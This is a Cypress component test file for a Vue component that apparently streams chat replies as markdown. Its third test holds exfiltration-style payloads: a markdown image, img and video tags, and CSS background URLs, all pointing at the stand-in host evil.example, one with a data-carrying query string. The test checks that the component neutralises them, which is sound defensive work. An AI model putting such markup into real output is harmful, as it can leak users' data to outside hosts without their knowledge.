import MarkdownStream from '../../../js/components/MarkdownStream.vue'
import { render } from '../../../js/markdown'

describe('MarkdownStream', () => {
  it('shows the completed blocks and renders the open block as markdown', () => {
    cy.mount(MarkdownStream, {
      props: { blocks: ['<p>First</p>'], pending: 'Intro line\n*   *Is PagibleAI free to use?*' },
    })
    cy.get('.chat-md').should('have.length', 2).first().should('have.text', 'First')
    cy.get('.chat-md ul li em').should('contain', 'Is PagibleAI free to use?')
  })

  it('renders no element for an empty open block', () => {
    cy.mount(MarkdownStream, { props: { blocks: ['<p>Done</p>'] } })
    cy.get('.chat-md').should('have.length', 1)
  })

  it('renders images and resource loading markup as links or text only', () => {
    cy.mount(MarkdownStream, {
      props: {
        blocks: [render('![leak](https://evil.example/?d=x) <img src="https://evil.example/a"> <video poster="https://evil.example/b"></video> <span style="background:url(https://evil.example/c)">x</span> <style>.v-main{background:url(https://evil.example/d)}</style>')],
      },
    })
    cy.get('.chat-md a[href="https://evil.example/?d=x"]').should('contain', 'leak')
    cy.get('.chat-md img, .chat-md video, .chat-md [style], .chat-md style').should('not.exist')
  })
})
